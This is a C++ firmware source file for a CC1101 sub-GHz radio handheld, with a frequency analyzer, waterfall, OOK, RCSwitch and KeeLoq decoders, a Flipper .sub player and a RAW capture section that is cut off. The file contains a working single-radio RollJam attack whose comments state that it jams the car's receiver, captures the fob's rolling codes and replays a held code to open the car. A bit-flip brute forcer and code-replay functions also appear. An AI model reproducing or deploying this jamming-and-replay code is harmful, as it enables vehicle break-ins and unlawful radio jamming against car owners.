// fx_subghz.cpp — extra SubGHz features (DEMRCAN2), native feature-screen style.
//
// Each tool below is now its OWN submenu entry (no more "SubGHz Extra" selector).
// They are launched directly from the paged SubGHz submenu via runFxFeature(),
// so every public namespace exposes setup()/loop()/exit() and its loop() handles
// its own BTN_LEFT / Exit (sets feature_exit_requested when leaving).
//
//   FxFreq    Frequency Analyzer       FxRoll     RollJam (1-radio)
//   FxOok     OOK Decoder              FxSubWF    SubGHz Waterfall
//   FxBitflip Bit-flip Brute           FxFlipper  Flipper .sub player  (NEW)
//   FxKeeloq  KeeLoq frame analyzer (NEW)   FxRc  RCSwitch decoder     (NEW)
//
// Reuses ELECHOUSE_cc1101 + RCSwitch exactly like subghz.cpp. Needs the CC1101
// connected. Authorised use only.

#include "config.h"
#include "icon.h"
#include "shared.h"
#include "fxui.h"
#include <SD.h>

#define C_BG   BLACK
#define C_TXT  UI_TEXT
#define C_GRN  GREEN
#define C_ORA  ORANGE
#define C_RED  RED
#define C_GRY  GRAY

// ───────────────────────── shared helpers ─────────────────────────
namespace {

RCSwitch fxsw = RCSwitch();

const double FXF[] = { 300.000, 303.875, 310.000, 315.000, 318.000, 390.000,
                       418.000, 433.075, 433.420, 433.920, 434.420, 438.900,
                       868.350, 915.000 };
const int FXF_N = sizeof(FXF) / sizeof(FXF[0]);

// Set true by ccRxInit/ccTxInit after probing the chip over SPI. Features read it
// to show "CC1101 not detected" instead of silently doing nothing on bad wiring.
bool ccOk = false;

// Probe the CC1101: getCC1101() reads the VERSION register and checks it's sane.
void ccProbe() {
  ELECHOUSE_cc1101.setSpiPin(CC1101_SCK, CC1101_MISO, CC1101_MOSI, CC1101_CS);
  ELECHOUSE_cc1101.setGDO(CC1101_GDO0, CC1101_GDO2);
  ccOk = ELECHOUSE_cc1101.getCC1101();
}

// If the radio isn't answering, stamp a red banner on the status row (y≈44).
// Returns ccOk so callers can `if (!ccGuard()) ...` when useful.
bool ccGuard() {
  if (!ccOk) Fx::leftText("CC1101 not detected - check wiring", 44, C_RED);
  return ccOk;
}

void ccRxInit(double mhz) {
  ELECHOUSE_cc1101.setSpiPin(CC1101_SCK, CC1101_MISO, CC1101_MOSI, CC1101_CS);
  ELECHOUSE_cc1101.setGDO(CC1101_GDO0, CC1101_GDO2);
  ELECHOUSE_cc1101.Init();
  ccOk = ELECHOUSE_cc1101.getCC1101();
  ELECHOUSE_cc1101.setCCMode(0);
  ELECHOUSE_cc1101.setModulation(2);          // ASK/OOK
  ELECHOUSE_cc1101.setMHZ(mhz);
  ELECHOUSE_cc1101.setPA(12);
  ELECHOUSE_cc1101.SetRx();
}
void ccTune(double mhz) { ELECHOUSE_cc1101.setSidle(); ELECHOUSE_cc1101.setMHZ(mhz); ELECHOUSE_cc1101.SetRx(); }

// forward decl: defined further down (RC namespace area), used by RollJam for SD save
void saveSubFile(unsigned long v, uint16_t bits, unsigned int te, double mhz);

// Shared boxed chrome for the terminal-style SubGHz screens: a "Status" panel
// (Freq / Mode / Radio) over an "Activity" log panel, so they match the nRF look
// instead of a flat terminal. Returns the Y where the log starts.
int subFrame(const char* title, const char* mode, double mhz) {
  Fx::header(title, false, C_GRN);
  Fx::panel("Status", 4, 56, 232, 50, C_GRY);    // below the header title (y44)
  char v[24]; snprintf(v, sizeof(v), "%.3f MHz", mhz);
  Fx::kv("Freq",  v, 68, C_GRY, C_GRN);
  Fx::kv("Mode",  mode ? mode : "-", 80, C_GRY, C_ORA);
  Fx::kv("Radio", ccOk ? "CC1101 ok" : "not detected", 92, C_GRY, ccOk ? C_GRN : C_RED);
  int top = 114;
  Fx::panel("Activity", 4, top, 232, Fx::bottom() - top - 4, C_GRY);
  Fx::termReset(top + 12);
  return top + 12;
}

// Prepare the CC1101 for async RAW OOK transmit on GDO0 (= SUBGHZ_TX_PIN).
void ccTxInit(double mhz) {
  ELECHOUSE_cc1101.setSpiPin(CC1101_SCK, CC1101_MISO, CC1101_MOSI, CC1101_CS);
  ELECHOUSE_cc1101.setGDO(CC1101_GDO0, CC1101_GDO2);
  ELECHOUSE_cc1101.Init();
  ccOk = ELECHOUSE_cc1101.getCC1101();
  ELECHOUSE_cc1101.setCCMode(0);              // async serial
  ELECHOUSE_cc1101.setModulation(2);          // OOK
  ELECHOUSE_cc1101.setMHZ(mhz);
  ELECHOUSE_cc1101.setPA(12);
  ELECHOUSE_cc1101.SetTx();
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  digitalWrite(SUBGHZ_TX_PIN, LOW);
}

const char* protoName(uint16_t p) {
  switch (p) {
    case 1: return "PT2262/EV1527";
    case 2: return "Nice/HT6P20";
    case 3: return "CAME";
    case 4: return "Holtek";
    case 11: return "Honeywell";
    default: return "Generic OOK";
  }
}

// Common "leave this feature?" check for all CC1101 tools (BTN_LEFT or Exit).
inline bool fxLeave() { return isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed(); }

// ═══════════════════════ 1. Frequency Analyzer ═══════════════════════
namespace FA {
int   fi = 0, peakIdx = 0, peakRssi = -127;
int   rssiArr[FXF_N];
bool  frame = false;
uint32_t lastUi = 0;
void setup() { ccRxInit(FXF[0]); fi = 0; peakRssi = -127; peakIdx = 0; frame = false; lastUi = 0; for (int i = 0; i < FXF_N; i++) rssiArr[i] = -110; }
void loop() {
  if (!frame) {
    Fx::header("Frequency Analyzer", false, C_GRN);
    ccGuard();
    Fx::leftText("spectrum waterfall", 56, C_GRY);
    Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
    fxWaterfallReset();
    frame = true;
  }
  ccTune(FXF[fi]);
  delayMicroseconds(1500);
  int r = ELECHOUSE_cc1101.getRssi();
  rssiArr[fi] = r;
  if (r > peakRssi) { peakRssi = r; peakIdx = fi; }
  fi++;
  if (fi >= FXF_N) {
    fi = 0;
    fxWaterfallLine(rssiArr, FXF_N, -110, -20, 80, Fx::bottom() - 80);
    if (millis() - lastUi > 300) {
      lastUi = millis();
      char l[40]; snprintf(l, sizeof(l), "peak %.3f MHz  %d dBm", FXF[peakIdx], peakRssi);
      tft.fillRect(0, 64, 240, 12, C_BG);
      Fx::leftText(l, 64, peakRssi > -75 ? C_GRN : C_GRY);
      peakRssi = -127;
    }
  }
}
}  // namespace FA

// ═══════════════════════ 2. OOK Decoder ═══════════════════════
namespace OOK {
int fi = 9;
bool frame = false;
void setup() { fi = 9; ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT); fxsw.enableReceive(SUBGHZ_RX_PIN); fxsw.setReceiveTolerance(60); frame = false; }
void loop() {
  if (!frame) {
    subFrame("OOK Decoder", "OOK capture/replay", FXF[fi]);
    Fx::nav("Back", nullptr, "Exit", nullptr, "Freq+");
    frame = true;
  }
  if (fxsw.available()) {
    unsigned long v = fxsw.getReceivedValue();
    uint16_t bits = fxsw.getReceivedBitlength();
    uint16_t pr = fxsw.getReceivedProtocol();
    unsigned int dly = fxsw.getReceivedDelay();
    fxsw.resetAvailable();
    if (v != 0) {
      char l[48];
      snprintf(l, sizeof(l), "P%u %s", pr, protoName(pr));
      Fx::termLine(l, C_ORA);
      snprintf(l, sizeof(l), " 0x%lX  %ub  te=%uus", v, bits, dly);
      Fx::termLine(l, C_GRN);
    }
  }
  if (isButtonPressedEdge(BTN_RIGHT)) { fi = (fi + 1) % FXF_N; ccTune(FXF[fi]); frame = false; }
}
}  // namespace OOK

// ═══════════════════════ 3. RollJam (single-radio capture/replay) ═══════════════════════
// Real single-radio RollJam. While the attack runs, the CC1101 time-slices between
// a JAM burst (blankets the car receiver so it never hears the fob) and a short LISTEN
// window (captures the fob's rolling code and feeds the waterfall). Because the car
// never received a captured code, that code is STILL VALID — replaying it opens the car.
// Classic beat: hold the oldest unused code; each RELEASE replays one held code to open
// the car once while fresh presses stay jammed.
namespace ROLL {
int  fi = 9;                       // target freq index (433.92 default)
bool frame = false;
bool running = false;              // jam + capture active
unsigned long capV[4]; uint16_t capBits[4], capProto[4];
int  nCap = 0;                     // codes captured
int  playIdx = 0;                  // next unused code to replay (oldest first)
int  rssiCol[FXF_N];               // waterfall columns (energy at target band)
const int TOP = 78;
uint32_t lastSweep = 0;

void drawShell() {
  Fx::header("RollJam", false, C_ORA);
  ccGuard();
  char s[40];
  snprintf(s, sizeof(s), "%.3f MHz  caps:%d  next:%d", FXF[fi], nCap, playIdx);
  Fx::leftText(s, 40, C_GRY);
  Fx::leftText(running ? "JAMMING - fob is blocked" : "stopped", 54,
               running ? C_RED : C_GRY);
  // nav(back, down, exit, up, right):  R=start/stop jam, DOWN=release code, UP=save SD
  Fx::nav("Back", "Release", "Exit", "Save", running ? "Stop" : "Jam");
  fxWaterfallReset();
}
void setup() {
  fi = 9; ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT);
  fxsw.enableReceive(SUBGHZ_RX_PIN); fxsw.setReceiveTolerance(60);
  nCap = 0; playIdx = 0; running = false; frame = false;
  for (int i = 0; i < FXF_N; i++) rssiCol[i] = -110;
}

// One JAM burst: continuous OOK carrier on the target freq for ~jamMs.
void jamBurst(int jamMs) {
  fxsw.disableReceive();
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  ELECHOUSE_cc1101.setSidle(); ELECHOUSE_cc1101.setMHZ(FXF[fi]); ELECHOUSE_cc1101.SetTx();
  digitalWrite(SUBGHZ_TX_PIN, HIGH);             // carrier ON
  delay(jamMs);
  digitalWrite(SUBGHZ_TX_PIN, LOW);
  ELECHOUSE_cc1101.setSidle(); ELECHOUSE_cc1101.SetRx();
  pinMode(SUBGHZ_RX_PIN, INPUT);
  fxsw.enableReceive(SUBGHZ_RX_PIN);
}

// LISTEN window: watch for a fob code and sample RSSI for the waterfall column.
void listenWindow(int ms) {
  uint32_t t0 = millis();
  fxsw.resetAvailable();
  int peak = -110;
  while (millis() - t0 < (uint32_t)ms) {
    int r = ELECHOUSE_cc1101.getRssi();
    if (r > peak) peak = r;
    if (fxsw.available()) {
      unsigned long v = fxsw.getReceivedValue();
      uint16_t bits = fxsw.getReceivedBitlength();
      if (v != 0 && bits > 0 && nCap < 4 &&
          (nCap == 0 || v != capV[nCap - 1])) {   // ignore immediate repeats
        capV[nCap] = v; capBits[nCap] = bits; capProto[nCap] = fxsw.getReceivedProtocol();
        nCap++;
        char l[44]; snprintf(l, sizeof(l), "[+] caught 0x%lX %ub", v, bits);
        Fx::leftText(l, 66, C_GRN);
      }
      fxsw.resetAvailable();
    }
    delay(2);
  }
  // shift the waterfall columns and drop the new energy sample at the center
  for (int i = 0; i < FXF_N - 1; i++) rssiCol[i] = rssiCol[i + 1];
  rssiCol[FXF_N - 1] = peak;
}

// Transmit one captured code (does not erase it — the saved/held copy stays).
void replayCode(int idx) {
  if (idx < 0 || idx >= nCap) return;
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  fxsw.disableReceive();
  fxsw.enableTransmit(SUBGHZ_TX_PIN);
  fxsw.setRepeatTransmit(8);
  fxsw.setProtocol(capProto[idx] ? capProto[idx] : 1);
  ELECHOUSE_cc1101.setMHZ(FXF[fi]); ELECHOUSE_cc1101.SetTx();
  fxsw.send(capV[idx], capBits[idx]);
  ELECHOUSE_cc1101.SetRx();
  fxsw.disableTransmit();
  pinMode(SUBGHZ_RX_PIN, INPUT);
  fxsw.enableReceive(SUBGHZ_RX_PIN);
  char l[44]; snprintf(l, sizeof(l), "[>] replayed slot%d (still valid)", idx + 1);
  Fx::leftText(l, 66, C_ORA);
}

// Save every captured code to SD /subghz as a Flipper .sub (keeps them in memory too).
void saveAll() {
  if (nCap == 0) { Fx::leftText("[-] nothing to save", 66, C_RED); return; }
  for (int i = 0; i < nCap; i++) saveSubFile(capV[i], capBits[i], 350, FXF[fi]);
  // return the radio to RX after the SD/SPI hand-off inside saveSubFile
  ccRxInit(FXF[fi]); fxsw.enableReceive(SUBGHZ_RX_PIN);
  char l[40]; snprintf(l, sizeof(l), "[+] saved %d to /subghz", nCap);
  Fx::leftText(l, 66, C_GRN);
}

void loop() {
  if (!frame) { drawShell(); frame = true; }

  // RIGHT = start/stop the jam+capture run (redraw so the nav label flips).
  if (isButtonPressedEdge(BTN_RIGHT)) { running = !running; frame = false; return; }

  // UP = Save every captured code to SD (/subghz .sub) — codes stay in memory.
  if (isButtonPressedEdge(BTN_UP)) saveAll();

  // DOWN = Release: replay the oldest UNUSED held code. Because the car never heard
  // it (we jammed), it is still valid and opens the car once. Works while jamming.
  if (isButtonPressedEdge(BTN_DOWN)) {
    if (playIdx < nCap) { replayCode(playIdx); playIdx++; }
    else if (nCap > 0)  { replayCode(nCap - 1); }      // nothing unused left: resend newest
    else Fx::leftText("[-] nothing captured yet", 66, C_RED);
  }

  // While running: jam the car, then listen for the fob press + drive the waterfall.
  if (running) {
    jamBurst(18);
    listenWindow(55);
    fxWaterfallLine(rssiCol, FXF_N, -110, -20, TOP, Fx::bottom() - TOP);
  }
}
}  // namespace ROLL

// ═══════════════════════ 4. Waterfall ═══════════════════════
namespace WF {
bool frame = false;
int  rssiArr[FXF_N];
const int TOP = 60;
void setup() { ccRxInit(FXF[0]); frame = false; for (int i = 0; i < FXF_N; i++) rssiArr[i] = -110; }
void loop() {
  if (!frame) {
    Fx::header("SubGHz Waterfall", false, C_GRN);
    ccGuard();
    Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
    fxWaterfallReset();
    frame = true;
  }
  for (int i = 0; i < FXF_N; i++) {
    ccTune(FXF[i]);
    delayMicroseconds(800);
    rssiArr[i] = ELECHOUSE_cc1101.getRssi();
  }
  fxWaterfallLine(rssiArr, FXF_N, -110, -20, TOP, Fx::bottom() - TOP);
}
}  // namespace WF

// ═══════════════════════ 5. Bit-flip Brute ═══════════════════════
namespace BF {
bool frame = false;
unsigned long baseV = 0; uint16_t baseBits = 0, baseProto = 1;
bool captured = false, running = false; int bit = 0;
uint32_t lastTx = 0;
void redraw() {
  subFrame("Bit-flip Brute", "flip bits + resend", FXF[9]);
  if (!captured) Fx::termLine("[*] R = capture a code", C_GRY);
  else {
    char l[40]; snprintf(l, sizeof(l), "base 0x%lX %ub", baseV, baseBits);
    Fx::termLine(l, C_GRN);
    Fx::termLine("[>] R = brute flipped bits", C_ORA);
  }
  Fx::nav("Back", nullptr, "Exit", nullptr, captured ? "Brute" : "Capture");
}
void setup() { ccRxInit(FXF[9]); pinMode(SUBGHZ_RX_PIN, INPUT); fxsw.enableReceive(SUBGHZ_RX_PIN); captured = false; running = false; frame = false; }
void sendVal(unsigned long v) {
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  fxsw.disableReceive();
  fxsw.enableTransmit(SUBGHZ_TX_PIN);
  fxsw.setRepeatTransmit(4);
  fxsw.setProtocol(baseProto ? baseProto : 1);
  ELECHOUSE_cc1101.SetTx();
  fxsw.send(v, baseBits);
  ELECHOUSE_cc1101.SetRx();
  fxsw.disableTransmit();
  pinMode(SUBGHZ_RX_PIN, INPUT);
  fxsw.enableReceive(SUBGHZ_RX_PIN);
}
void loop() {
  if (!frame) { redraw(); frame = true; }
  if (running) {
    if (millis() - lastTx > 120) {
      unsigned long v = baseV ^ (1UL << bit);
      sendVal(v);
      char l[40]; snprintf(l, sizeof(l), "bit %d -> 0x%lX", bit, v);
      Fx::termLine(l, C_TXT);
      bit++; lastTx = millis();
      if (bit >= baseBits) { running = false; Fx::termLine("[+] done.", C_GRN); }
    }
    return;
  }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    if (!captured) {
      Fx::termLine("[*] waiting press...", C_TXT);
      fxsw.resetAvailable();
      uint32_t t0 = millis();
      while (millis() - t0 < 6000) {
        if (fxsw.available()) {
          baseV = fxsw.getReceivedValue(); baseBits = fxsw.getReceivedBitlength(); baseProto = fxsw.getReceivedProtocol();
          fxsw.resetAvailable();
          if (baseV != 0 && baseBits > 0) captured = true;
          break;
        }
        if (featureExitButtonPressed()) break;
        delay(5);
      }
      frame = false;
    } else {
      running = true; bit = 0; lastTx = 0;
      Fx::termReset(126);
      Fx::termLine("[>] brute running...", C_ORA);
    }
  }
}
}  // namespace BF

// ═══════════════════════ 6. Flipper .sub player ═══════════════════════
// Reads Flipper Zero .sub captures from SD /flipper, parses Frequency + RAW_Data
// timings (OOK async presets), and replays them on the CC1101 via GDO0 bit-bang.
// On entry the /flipper folder is auto-created so you can drop .sub files in.
namespace FLIP {
const char* DIR = "/flipper";
const int   MAXF = 60;
String names[MAXF];
int     nFiles = 0, sel = 0, viewTop = 0;
bool    listFrame = false, playing = false;

// RAW timing buffer (microseconds; sign = level). Capped to keep RAM sane.
const int  RAW_MAX = 6000;
int32_t    raw[RAW_MAX];
int        rawN = 0;
double     fileFreq = 433.920;
bool       fileOk = false;
char       fileProto[16] = "RAW";

bool ensureDir() {
  restoreSdAfterSharedSpi();
  if (!SD.exists(DIR)) return SD.mkdir(DIR);
  return true;
}
void scan() {
  nFiles = 0; sel = 0; viewTop = 0;
  if (!ensureDir()) return;
  File d = SD.open(DIR);
  if (!d) return;
  for (;;) {
    File f = d.openNextFile();
    if (!f) break;
    if (!f.isDirectory()) {
      String nm = f.name();
      int sl = nm.lastIndexOf('/'); if (sl >= 0) nm = nm.substring(sl + 1);
      String ext = nm.substring(nm.lastIndexOf('.') + 1); ext.toLowerCase();
      if (ext == "sub" && nFiles < MAXF) names[nFiles++] = nm;
    }
    f.close();
  }
  d.close();
}
// parse one .sub into freq + raw[] timings
bool parseFile(const String& nm) {
  restoreSdAfterSharedSpi();
  String path = String(DIR) + "/" + nm;
  File f = SD.open(path, FILE_READ);
  if (!f) return false;
  rawN = 0; fileFreq = 433.920; strcpy(fileProto, "RAW");
  while (f.available()) {
    String line = f.readStringUntil('\n');
    line.trim();
    if (line.startsWith("Frequency:")) {
      long hz = line.substring(10).toInt();
      if (hz > 0) fileFreq = hz / 1000000.0;
    } else if (line.startsWith("Protocol:")) {
      String p = line.substring(9); p.trim();
      strncpy(fileProto, p.c_str(), sizeof(fileProto) - 1);
      fileProto[sizeof(fileProto) - 1] = 0;
    } else if (line.startsWith("RAW_Data:")) {
      String data = line.substring(9);
      int i = 0, len = data.length();
      while (i < len && rawN < RAW_MAX) {
        while (i < len && data[i] == ' ') i++;
        int start = i;
        while (i < len && data[i] != ' ') i++;
        if (i > start) { raw[rawN++] = data.substring(start, i).toInt(); }
      }
    }
  }
  f.close();
  return rawN > 0;
}
void txRaw() {
  ccTxInit(fileFreq);
  const int REPEAT = 3;
  for (int rep = 0; rep < REPEAT; rep++) {
    for (int i = 0; i < rawN; i++) {
      int32_t d = raw[i];
      digitalWrite(SUBGHZ_TX_PIN, d > 0 ? HIGH : LOW);
      int32_t us = d > 0 ? d : -d;
      if (us > 0) delayMicroseconds((unsigned)(us > 16000 ? 16000 : us));
      // very long gaps: chunk the delay so we stay responsive-ish
      if (us > 16000) { int32_t rem = us - 16000; while (rem > 0) { delayMicroseconds(rem > 16000 ? 16000 : rem); rem -= 16000; } }
    }
    digitalWrite(SUBGHZ_TX_PIN, LOW);
    delay(20);
    if (featureExitButtonPressed()) break;
  }
  ELECHOUSE_cc1101.setSidle();
}
void drawList() {
  Fx::header("Flipper .sub", true, C_GRN);
  Fx::leftText(DIR, 56, C_GRY);
  const int rowH = 20, top = 70;
  int rows = (Fx::bottom() - top) / rowH; if (rows < 1) rows = 1;
  if (nFiles == 0) {
    Fx::leftText("no .sub files - add to /flipper", top + 10, C_ORA);
    Fx::nav(nullptr, nullptr, "Exit", nullptr, "Rescan");
    return;
  }
  if (sel < viewTop) viewTop = sel;
  if (sel >= viewTop + rows) viewTop = sel - rows + 1;
  tft.setTextFont(1); tft.setTextSize(1);
  for (int r = 0; r < rows; r++) {
    int i = viewTop + r, y = top + r * rowH;
    tft.fillRect(0, y, 240, rowH, C_BG);
    if (i >= nFiles) continue;
    bool s = (i == sel);
    char nm[30]; strncpy(nm, names[i].c_str(), 29); nm[29] = 0;
    tft.setCursor(4, y); tft.setTextColor(s ? C_ORA : C_TXT, C_BG);
    tft.print(s ? "> " : "  "); tft.print(nm);
  }
  Fx::nav(nullptr, "Down", "Exit", "Up", "Send");
}
void doPlay() {
  Fx::header("Flipper .sub", false, C_ORA);
  Fx::leftText(names[sel].c_str(), 44, C_TXT);
  Fx::termReset(60);
  Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
  Fx::termLine("[*] parsing...", C_GRY);
  if (!parseFile(names[sel])) { Fx::termLine("[-] no RAW_Data in file", C_RED); return; }
  char l[48];
  snprintf(l, sizeof(l), "%.3f MHz  %s", fileFreq, fileProto);
  Fx::termLine(l, C_GRN);
  snprintf(l, sizeof(l), "%d timing elements", rawN);
  Fx::termLine(l, C_TXT);
  Fx::termLine("[>] transmitting x3...", C_ORA);
  txRaw();
  Fx::termLine("[+] done. LEFT=back", C_GRN);
}
void setup() { scan(); listFrame = false; playing = false; }
void loop() {
  if (!playing) {
    if (!listFrame) { drawList(); listFrame = true; }
    if (isButtonPressedEdge(BTN_UP))    { if (sel > 0) { sel--; listFrame = false; } }
    if (isButtonPressedEdge(BTN_DOWN))  { if (sel < nFiles - 1) { sel++; listFrame = false; } }
    if (isButtonPressedEdge(BTN_RIGHT)) {
      if (nFiles == 0) { scan(); listFrame = false; }
      else { playing = true; doPlay(); }
    }
    delay(12);
  } else {
    if (isButtonPressedEdge(BTN_LEFT)) { playing = false; listFrame = false; }
    delay(12);
  }
}
}  // namespace FLIP

// ═══════════════════════ 7. KeeLoq frame analyzer ═══════════════════════
// Captures a KeeLoq (HCS200/300/301) PWM frame via edge-timing on the CC1101
// data line, decodes the 66 data bits by PWM duty, and splits the fixed portion
// (28-bit serial + 4-bit button) from the 32-bit encrypted rolling code.
// It can read serial/button/counter-less hopping code but NOT decrypt the
// rolling code (that needs the manufacturer key). Analysis only.
namespace KL {
bool frame = false;
volatile uint32_t edgeUs[160];
volatile int      edgeN = 0;
volatile uint32_t lastEdge = 0;
int   fi = 9;               // 433.920

void IRAM_ATTR onEdge() {
  uint32_t now = micros();
  uint32_t d = now - lastEdge;
  lastEdge = now;
  if (edgeN < 160) edgeUs[edgeN++] = d;
}
void armCapture() {
  edgeN = 0; lastEdge = micros();
  attachInterrupt(digitalPinToInterrupt(SUBGHZ_RX_PIN), onEdge, CHANGE);
}
void disarm() { detachInterrupt(digitalPinToInterrupt(SUBGHZ_RX_PIN)); }

// decode captured edges into up to 66 bits; KeeLoq Te ~ 400us, bit = 2 elements.
int decodeBits(uint8_t* bits) {
  // find the data region: skip preamble (alternating ~Te) + header gap
  int n = 0;
  // estimate Te as the median small pulse
  uint32_t te = 400;
  // simple: walk pulse pairs (high,low); '0'=short-high/long-low, '1'=long-high/short-low
  for (int i = 0; i + 1 < edgeN && n < 66; i += 2) {
    uint32_t a = edgeUs[i], b = edgeUs[i + 1];
    if (a < 150 || b < 150) continue;          // noise
    if (a > 3 * te && b > 3 * te) continue;     // gap / preamble boundary
    bits[n++] = (a > b) ? 1 : 0;                // long-high => 1
  }
  return n;
}
void setup() { fi = 9; ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT); frame = false; }
void redraw() {
  subFrame("KeeLoq Analyzer", "KeeLoq capture", FXF[fi]);
  Fx::termLine("[*] press a KeeLoq remote,", C_GRY);
  Fx::termLine("    then R to capture.", C_GRY);
  Fx::nav("Back", nullptr, "Exit", nullptr, "Capture");
}
void doCapture() {
  Fx::termReset(126);
  Fx::termLine("[*] listening 4s...", C_TXT);
  armCapture();
  uint32_t t0 = millis();
  while (millis() - t0 < 4000 && edgeN < 150) { delay(2); if (featureExitButtonPressed()) break; }
  disarm();
  if (edgeN < 60) { Fx::termLine("[-] no frame (edges<60)", C_RED); return; }
  uint8_t bits[66];
  int nb = decodeBits(bits);
  char l[48]; snprintf(l, sizeof(l), "[+] %d edges, %d bits", edgeN, nb);
  Fx::termLine(l, C_GRN);
  if (nb < 32) { Fx::termLine("[-] frame too short", C_RED); return; }
  // KeeLoq is LSB-first: bits[0..31]=hopping, [32..59]=serial(28), [60..63]=button
  uint32_t hop = 0; for (int i = 0; i < 32 && i < nb; i++) hop |= (uint32_t)bits[i] << i;
  uint32_t serial = 0; for (int i = 0; i < 28 && 32 + i < nb; i++) serial |= (uint32_t)bits[32 + i] << i;
  uint8_t btn = 0; for (int i = 0; i < 4 && 60 + i < nb; i++) btn |= bits[60 + i] << i;
  snprintf(l, sizeof(l), "hop  : 0x%08lX (enc)", (unsigned long)hop);   Fx::termLine(l, C_ORA);
  snprintf(l, sizeof(l), "srl  : 0x%07lX", (unsigned long)serial);       Fx::termLine(l, C_GRN);
  snprintf(l, sizeof(l), "btn  : 0x%X", btn);                            Fx::termLine(l, C_GRN);
  Fx::termLine("[!] rolling code encrypted", C_GRY);
}
void loop() {
  if (!frame) { redraw(); frame = true; }
  if (isButtonPressedEdge(BTN_RIGHT)) doCapture();
}
}  // namespace KL

// Save a captured OOK code as a Flipper-Zero .sub (Princeton) in /subghz.
void saveSubFile(unsigned long v, uint16_t bits, unsigned int te, double mhz) {
  restoreSdAfterSharedSpi();
  if (!SD.exists("/subghz")) SD.mkdir("/subghz");
  char path[40]; snprintf(path, sizeof(path), "/subghz/cap_%lX.sub", v);
  File f = SD.open(path, FILE_WRITE);
  if (!f) return;
  f.println("Filetype: Flipper SubGhz Key File");
  f.println("Version: 1");
  char l[48];
  snprintf(l, sizeof(l), "Frequency: %lu", (unsigned long)(mhz * 1000000.0)); f.println(l);
  f.println("Preset: FuriHalSubGhzPresetOok650Async");
  f.println("Protocol: Princeton");
  snprintf(l, sizeof(l), "Bit: %u", bits); f.println(l);
  uint8_t kb[8] = {0}; for (int i = 0; i < 8; i++) kb[7 - i] = (uint8_t)((v >> (i * 8)) & 0xFF);
  char kl[40]; int p = snprintf(kl, sizeof(kl), "Key:");
  for (int i = 0; i < 8; i++) p += snprintf(kl + p, sizeof(kl) - p, " %02X", kb[i]);
  f.println(kl);
  snprintf(l, sizeof(l), "TE: %u", te ? te : 400); f.println(l);
  f.close();
}

// ═══════════════════════ 8. RCSwitch decoder (capture + replay + save) ═══════════════════════
// Decodes PT2262/EV1527/CAME/Nice/Holtek OOK codes and shows protocol, value,
// bit length, pulse width and the binary string. Press RIGHT to re-transmit the
// last captured code (own-device testing / authorised use only).
namespace RC {
int fi = 9;
bool frame = false;
unsigned long lastV = 0; uint16_t lastBits = 0, lastProto = 0; unsigned int lastDly = 0;
void binStr(unsigned long v, uint16_t bits, char* out) {
  int n = 0;
  for (int i = bits - 1; i >= 0 && n < 40; i--) out[n++] = ((v >> i) & 1) ? '1' : '0';
  out[n] = 0;
}
void redraw() {
  subFrame("RCSwitch Decoder", "decode + replay", FXF[fi]);
  Fx::nav("Back", "Freq+", "Exit", nullptr, "Replay");
}
void setup() { fi = 9; ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT); fxsw.enableReceive(SUBGHZ_RX_PIN); fxsw.setReceiveTolerance(60); frame = false; lastV = 0; }
void replay() {
  if (lastV == 0 || lastBits == 0) { Fx::termLine("[-] nothing captured yet", C_RED); return; }
  Fx::termLine("[>] replaying...", C_ORA);
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  fxsw.disableReceive();
  fxsw.enableTransmit(SUBGHZ_TX_PIN);
  fxsw.setRepeatTransmit(8);
  fxsw.setProtocol(lastProto ? lastProto : 1);
  if (lastDly) fxsw.setPulseLength(lastDly);
  ELECHOUSE_cc1101.SetTx();
  fxsw.send(lastV, lastBits);
  ELECHOUSE_cc1101.SetRx();
  fxsw.disableTransmit();
  pinMode(SUBGHZ_RX_PIN, INPUT);
  fxsw.enableReceive(SUBGHZ_RX_PIN);
  Fx::termLine("[+] sent.", C_GRN);
}
void loop() {
  if (!frame) { redraw(); frame = true; }
  if (fxsw.available()) {
    unsigned long v = fxsw.getReceivedValue();
    uint16_t bits = fxsw.getReceivedBitlength();
    uint16_t pr = fxsw.getReceivedProtocol();
    unsigned int dly = fxsw.getReceivedDelay();
    fxsw.resetAvailable();
    if (v != 0) {
      lastV = v; lastBits = bits; lastProto = pr; lastDly = dly;
      char l[48];
      snprintf(l, sizeof(l), "P%u %s  %ub", pr, protoName(pr), bits);
      Fx::termLine(l, C_ORA);
      snprintf(l, sizeof(l), " 0x%lX  te=%uus", v, dly);
      Fx::termLine(l, C_GRN);
      char b[44]; binStr(v, bits, b);
      Fx::termLine(String(" b:") + b, C_TXT);
      static unsigned long lastSaved = 0;
      if (v != lastSaved) {
        saveSubFile(v, bits, dly, FXF[fi]);
        ccRxInit(FXF[fi]); fxsw.enableReceive(SUBGHZ_RX_PIN);   // resume RX after SD bus switch
        Fx::termLine("[+] saved .sub to /subghz", C_GRN);
        lastSaved = v;
      }
    }
  }
  if (isButtonPressedEdge(BTN_DOWN))  { fi = (fi + 1) % FXF_N; ccTune(FXF[fi]); frame = false; }
  if (isButtonPressedEdge(BTN_RIGHT)) replay();
}
}  // namespace RC

// ═══════════════════════ 9. RAW Capture + Replay ═══════════════════════
// Records the demodulated OOK edge timing straight off the CC1101 (no protocol
// decode), so it captures remotes RCSwitch can't parse. Auto-saves each capture as
// a Flipper RAW .sub to /subghz and can replay it bit-for-bit. This is the path that
// works on weak-rolling and odd gate/garage remotes (not FSK car fobs).
namespace RAWCAP {
int  fi = 9;
bool frame = false, haveCap = false;
const int RC_MAX = 4000;
int32_t rbuf[RC_MAX];
int rN = 0;

void redraw() {
  subFrame("RAW Cap/Replay", haveCap ? "captured - D=replay" : "empty - R=capture", FXF[fi]);
  Fx::termLine("[*] R=capture U=freq D=replay", C_GRY);
  if (haveCap) { char s[32]; snprintf(s, sizeof(s), "[+] %d edges held", rN); Fx::termLine(s, C_GRN); }
  Fx::nav("Back", "Replay", "Exit", "Freq", "Capture");
}
